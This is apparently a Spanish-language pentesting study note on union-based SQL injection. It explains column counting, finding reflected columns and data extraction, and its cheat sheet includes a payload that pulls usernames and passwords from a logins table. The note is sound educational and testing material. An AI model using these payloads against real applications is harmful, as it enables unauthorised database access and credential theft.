---
tags:
  - webapp
  - sqli
  - union
---
## Conceptos Clave (TL;DR)

* La cláusula `UNION` combina el resultado de dos o más sentencias `SELECT` en un único conjunto de resultados.
* Es la base de la **Union-based SQLi**: se añade un `SELECT` propio que devuelve datos arbitrarios (otras tablas) dentro de la respuesta visible de la aplicación.
* Requisitos: ambas consultas deben tener el **mismo número de columnas** y **tipos de datos compatibles** en cada posición.
* Primero hay que averiguar el número de columnas (con `ORDER BY` o `UNION SELECT NULL,...`) y qué columnas se reflejan en la salida.

## Herramientas Clave

* **Navegador / Burp**: Para observar qué columnas aparecen en la página.

## Metodología Paso a Paso

### Fase 1: Contar columnas
Usar `ORDER BY N` incrementando N hasta que la consulta falle; el último valor válido es el número de columnas. Alternativa: `UNION SELECT NULL,NULL,...` ajustando NULLs.

### Fase 2: Identificar columnas visibles
Sustituir los NULL por marcadores (`1,2,3`) para ver qué posiciones se imprimen en la respuesta.

### Fase 3: Extraer datos
Colocar las funciones/columnas de interés en las posiciones visibles.

## Cheat Sheet de Comandos

```sql
-- CONTAR COLUMNAS CON ORDER BY
' ORDER BY 1-- -
' ORDER BY 2-- -
' ORDER BY 3-- -   (si falla aquí => hay 2 columnas)

-- CONTAR COLUMNAS CON UNION + NULL
' UNION SELECT NULL-- -
' UNION SELECT NULL,NULL-- -
' UNION SELECT NULL,NULL,NULL-- -

-- IDENTIFICAR COLUMNAS REFLEJADAS
' UNION SELECT 1,2,3-- -
-- Los números que aparezcan en pantalla son las posiciones usables

-- EXTRAER DATOS EN LAS POSICIONES VISIBLES
' UNION SELECT 1,username,password FROM logins-- -
```

## "Gotchas" y Troubleshooting

* **Número de columnas exacto**: Si no coincide, MySQL devuelve `The used SELECT statements have a different number of columns`.
* **Tipos incompatibles**: Si una posición espera número y pones texto, puede fallar; `NULL` es compatible con cualquier tipo, por eso se usa para contar.
* **Columna visible**: No todas las columnas de la consulta original se imprimen; usar `1,2,3` para localizar cuáles sí, y colocar ahí los datos reales.
